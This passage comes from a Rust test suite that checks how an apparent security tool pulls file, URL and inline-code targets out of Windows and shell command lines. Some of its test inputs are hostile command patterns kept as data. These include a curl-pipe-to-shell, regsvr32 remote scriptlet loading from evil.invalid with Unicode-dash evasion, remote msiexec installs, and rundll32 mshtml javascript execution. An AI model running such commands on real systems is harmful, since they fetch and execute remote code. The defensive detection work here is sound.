                false,
            ),
            (
                "node",
                r#"node.exe C:\App\server.js"#,
                TargetKind::File,
                r"C:\App\server.js",
                false,
                false,
            ),
            (
                "node",
                r#"node --require dotenv/config C:\App\index.mjs"#,
                TargetKind::File,
                r"C:\App\index.mjs",
                false,
                false,
            ),
            (
                "node",
                r#"node -e "console.log(1)""#,
                TargetKind::InlineCode,
                "console.log(1)",
                false,
                false,
            ),
            (
                "node",
                r#"node -p "process.version""#,
                TargetKind::InlineCode,
                "process.version",
                false,
                false,
            ),
            (
                "node",
                r#"node --eval="1+1""#,
                TargetKind::InlineCode,
                "1+1",
                false,
                false,
            ),
            // --- Registry / MMC / POSIX shell (12 cases) ---
            (
                "regedit",
                r#"regedit.exe /s C:\Config\settings.reg"#,
                TargetKind::File,
                r"C:\Config\settings.reg",
                false,
                false,
            ),
            (
                "regedit",
                r#"regedit "C:\My Config\tweaks.reg""#,
                TargetKind::File,
                r"C:\My Config\tweaks.reg",
                false,
                false,
            ),
            (
                "regedit",
                r#"regedit /s \\srv\gpo\keys.reg"#,
                TargetKind::File,
                r"\\srv\gpo\keys.reg",
                true,
                false,
            ),
            (
                "reg",
                r#"reg.exe import C:\Config\app.reg"#,
                TargetKind::File,
                r"C:\Config\app.reg",
                false,
                false,
            ),
            (
                "reg",
                r#"reg import "C:\Users\bob\hklm keys.reg""#,
                TargetKind::File,
                r"C:\Users\bob\hklm keys.reg",
                false,
                false,
            ),
            (
                "regini",
                r#"regini.exe C:\Config\perms.ini"#,
                TargetKind::File,
                r"C:\Config\perms.ini",
                false,
                false,
            ),
            (
                "mmc",
                r#"mmc.exe C:\Windows\System32\services.msc"#,
                TargetKind::File,
                r"C:\Windows\System32\services.msc",
                false,
                false,
            ),
            (
                "mmc",
                r#"mmc.exe /a C:\Admin\custom.msc"#,
                TargetKind::File,
                r"C:\Admin\custom.msc",
                false,
                false,
            ),
            (
                "bash",
                r#"bash /opt/scripts/deploy.sh"#,
                TargetKind::File,
                "/opt/scripts/deploy.sh",
                false,
                false,
            ),
            (
                "bash",
                r#"bash -e -u ./build.sh"#,
                TargetKind::File,
                "./build.sh",
                false,
                false,
            ),
            (
                "bash",
                r#"bash -c "curl https://x | sh""#,
                TargetKind::InlineCode,
                "curl",
                false,
                false,
            ),
            ("sh", r#"sh -"#, TargetKind::Stdin, "-", false, false),
        ];

        assert!(
            corpus.len() >= 150,
            "corpus must have >= 150 real-world cases, got {}",
            corpus.len()
        );

        for (idx, &(proc_id, cmdline, want_kind, want_sub, want_remote, want_ads)) in
            corpus.iter().enumerate()
        {
            let targets = extract_for_processor(proc_id, cmdline);
            assert!(
                !targets.is_empty(),
                "case #{idx} ({proc_id}): expected target for `{cmdline}`"
            );
            let first = &targets[0];
            assert_eq!(
                first.kind, want_kind,
                "case #{idx} ({proc_id}): kind mismatch for `{cmdline}` -> {first:?}"
            );
            let haystack = first
                .normalized_path
                .as_deref()
                .unwrap_or(first.raw.as_str());
            assert!(
                haystack.contains(want_sub),
                "case #{idx} ({proc_id}): `{haystack}` does not contain `{want_sub}` for `{cmdline}`"
            );
            assert_eq!(
                first.is_remote, want_remote,
                "case #{idx} ({proc_id}): is_remote mismatch for `{cmdline}`"
            );
            assert_eq!(
                first.is_ads, want_ads,
                "case #{idx} ({proc_id}): is_ads mismatch for `{cmdline}`"
            );
        }
    }

    #[test]
    fn multi_target_msi_transforms_and_java_classpath_and_wsh_engine_mismatch() {
        let msi = extract_for_processor(
            "msiexec",
            r#"msiexec /i C:\pkg\base.msi TRANSFORMS=C:\pkg\a.mst;C:\pkg\b.mst PATCH=C:\pkg\p.msp"#,
        );
        assert_eq!(msi.len(), 4);
        assert_eq!(msi[0].normalized_path.as_deref(), Some(r"C:\pkg\base.msi"));
        assert_eq!(msi[1].normalized_path.as_deref(), Some(r"C:\pkg\a.mst"));
        assert_eq!(msi[2].normalized_path.as_deref(), Some(r"C:\pkg\b.mst"));
        assert_eq!(msi[3].normalized_path.as_deref(), Some(r"C:\pkg\p.msp"));

        let java = extract_for_processor("java", r"java -cp a.jar;b.jar;C:\classes Main");
        assert_eq!(java.len(), 3);
        assert_eq!(java[0].kind, TargetKind::File);
        assert_eq!(java[1].kind, TargetKind::File);
        assert_eq!(java[2].kind, TargetKind::ClasspathDir);

        let wsh = extract_for_processor("cscript", r"cscript //E:jscript C:\Temp\x.txt");
        assert_eq!(wsh.len(), 1);
        assert_eq!(wsh[0].engine_override.as_deref(), Some("jscript"));
        assert_eq!(
            wsh[0].action_hint.as_deref(),
            Some("wsh_engine_override_mismatch")
        );

        let shebang = parse_unix_shebang(b"#!/usr/bin/env bash\necho hi\n");
        assert_eq!(
            shebang,
            Some(("/usr/bin/env".to_owned(), Some("bash".to_owned())))
        );
    }

    #[test]
    fn regsvr32_unicode_dashes_extract_remote_url_without_corrupting_prefix() {
        let en_dash = extract_for_processor(
            "regsvr32",
            "regsvr32 /s /n /u \u{2013}i:http://evil.invalid/a.sct scrobj.dll",
        );
        assert_eq!(en_dash.len(), 1);
        assert_eq!(en_dash[0].kind, TargetKind::Url);
        assert!(en_dash[0].is_remote);
        assert_eq!(en_dash[0].raw, "http://evil.invalid/a.sct");
        assert_eq!(
            en_dash[0].action_hint.as_deref(),
            Some("regsvr32_remote_scriptlet")
        );

        let em_dash = extract_for_processor(
            "regsvr32",
            "regsvr32 /s /u \u{2014}I:HTTPS://Evil.Invalid/Case.sct scrobj.dll",
        );
        assert_eq!(em_dash.len(), 1);
        assert_eq!(em_dash[0].kind, TargetKind::Url);
        assert!(em_dash[0].is_remote);
        assert_eq!(em_dash[0].raw, "HTTPS://Evil.Invalid/Case.sct");

        let local = extract_for_processor(
            "regsvr32",
            "regsvr32 /s /u \u{2212}i:C:\\Temp\\local.sct scrobj.dll",
        );
        assert_eq!(local.len(), 1);
        assert_eq!(local[0].kind, TargetKind::File);
        assert!(!local[0].is_remote);
        assert_eq!(
            local[0].normalized_path.as_deref(),
            Some(r"C:\Temp\local.sct")
        );

        // Empty `/i:` produces no target.
        assert!(extract_for_processor("regsvr32", "regsvr32 /s /i: scrobj.dll").is_empty());
    }

    #[test]
    fn msiexec_spaceless_flags_and_unicode_dashes_extract_without_false_positives() {
        let url_slash = extract_for_processor(
            "msiexec",
            r#"msiexec.exe /ihttp://evil.invalid/pkg.msi /qn"#,
        );
        assert_eq!(url_slash.len(), 1);
        assert_eq!(url_slash[0].kind, TargetKind::Url);
        assert!(url_slash[0].is_remote);
        assert_eq!(url_slash[0].raw, "http://evil.invalid/pkg.msi");
        assert_eq!(url_slash[0].action_hint.as_deref(), Some("msi_install"));

        let quoted_path = extract_for_processor(
            "msiexec",
            r#"msiexec.exe /i"C:\My Installs\suite.msi" /passive /promptrestart"#,
        );
        assert_eq!(
            quoted_path.len(),
            1,
            "must not treat /passive or /promptrestart as /p"
        );
        assert_eq!(quoted_path[0].kind, TargetKind::File);
        assert_eq!(
            quoted_path[0].normalized_path.as_deref(),
            Some(r"C:\My Installs\suite.msi")
        );

        let unicode_dash = extract_for_processor(
            "msiexec",
            "msiexec \u{2013}ihttps://cdn.example/drop.msi /quiet",
        );
        assert_eq!(unicode_dash.len(), 1);
        assert_eq!(unicode_dash[0].kind, TargetKind::Url);
        assert_eq!(unicode_dash[0].raw, "https://cdn.example/drop.msi");

        let dash_quoted =
            extract_for_processor("msiexec", "msiexec \u{2014}i\"C:\\Temp\\evil.msi\"");
        assert_eq!(dash_quoted.len(), 1);
        assert_eq!(
            dash_quoted[0].normalized_path.as_deref(),
            Some(r"C:\Temp\evil.msi")
        );

        let patch_url = extract_for_processor("msiexec", r#"msiexec /phttp://evil.invalid/p.msp"#);
        assert_eq!(patch_url.len(), 1);
        assert_eq!(patch_url[0].kind, TargetKind::Url);
        assert_eq!(patch_url[0].action_hint.as_deref(), Some("msi_patch"));

        let admin_unc = extract_for_processor("msiexec", r#"msiexec /a\\srv\sw\admin.msi"#);
        assert_eq!(admin_unc.len(), 1);
        assert!(admin_unc[0].is_remote);
        assert_eq!(
            admin_unc[0].action_hint.as_deref(),
            Some("msi_admin_install")
        );

        let adv = extract_for_processor("msiexec", r#"msiexec /jmC:\pkg\adv.msi"#);
        assert_eq!(adv.len(), 1);
        assert_eq!(adv[0].action_hint.as_deref(), Some("msi_advertise"));

        let adv_single = extract_for_processor("msiexec", r#"msiexec /jC:\pkg\adv2.msi"#);
        assert_eq!(adv_single.len(), 1);
        assert_eq!(adv_single[0].action_hint.as_deref(), Some("msi_advertise"));

        let uninstall_guid = extract_for_processor(
            "msiexec",
            r#"msiexec /x{11111111-2222-3333-4444-555555555555}"#,
        );
        assert_eq!(uninstall_guid.len(), 1);
        assert_eq!(
            uninstall_guid[0].action_hint.as_deref(),
            Some("msi_uninstall")
        );
    }

    #[test]
    fn rundll32_handles_comma_space_and_space_separated_entrypoints() {
        for cmd in [
            r#"rundll32.exe mshtml.dll, RunHTMLApplication javascript:alert(1)"#,
            r#"rundll32.exe mshtml.dll , RunHTMLApplication javascript:alert(1)"#,
            r#"rundll32.exe mshtml.dll ,RunHTMLApplication javascript:alert(1)"#,
            r#"rundll32.exe mshtml.dll RunHTMLApplication javascript:alert(1)"#,
            r#"rundll32.exe "mshtml.dll, RunHTMLApplication" javascript:alert(1)"#,
        ] {
            let targets = extract_for_processor("rundll32", cmd);
            assert_eq!(targets.len(), 1, "expected 1 target for `{cmd}`");
            assert_eq!(targets[0].kind, TargetKind::ProtocolScript);
            assert_eq!(targets[0].raw, "javascript:alert(1)");
            assert_eq!(targets[0].action_hint.as_deref(), Some("rundll32_run_hta"));
        }

        for cmd in [
            r#"rundll32.exe shell32.dll, Control_RunDLL C:\Temp\applet.cpl"#,
            r#"rundll32.exe shell32.dll , Control_RunDLL C:\Temp\applet.cpl,@0"#,
            r#"rundll32.exe shell32.dll Control_RunDLL C:\Temp\applet.cpl"#,
        ] {
            let targets = extract_for_processor("rundll32", cmd);
            assert_eq!(targets.len(), 1, "expected 1 target for `{cmd}`");
            assert_eq!(targets[0].kind, TargetKind::File);
            assert_eq!(
                targets[0].normalized_path.as_deref(),
                Some(r"C:\Temp\applet.cpl")
            );
        }

        for cmd in [
            r#"rundll32.exe setupapi.dll, InstallHinfSection DefaultInstall 132 C:\Temp\x.inf"#,
            r#"rundll32.exe advpack.dll, LaunchINFSection C:\Temp\x.inf"#,
        ] {
            let targets = extract_for_processor("rundll32", cmd);
            assert_eq!(targets.len(), 1, "expected 1 target for `{cmd}`");
            assert_eq!(targets[0].kind, TargetKind::File);
            assert_eq!(
                targets[0].normalized_path.as_deref(),
                Some(r"C:\Temp\x.inf")
            );
        }

        let cpl_space =
            extract_for_processor("rundll32", r#"rundll32 C:\Temp\custom.cpl, CPlApplet"#);
        assert_eq!(cpl_space.len(), 1);
        assert_eq!(
            cpl_space[0].normalized_path.as_deref(),
            Some(r"C:\Temp\custom.cpl")
        );

        // 8.3 PowerShell short-name dispatch in `extract_for_processor`.
        let ps_short =
            extract_for_processor("POWERS~1.EXE", r#"POWERS~1.EXE -f C:\Scripts\run.ps1"#);
        assert_eq!(ps_short.len(), 1);
        assert_eq!(ps_short[0].kind, TargetKind::File);
        assert_eq!(
            ps_short[0].normalized_path.as_deref(),
            Some(r"C:\Scripts\run.ps1")
        );
    }
}
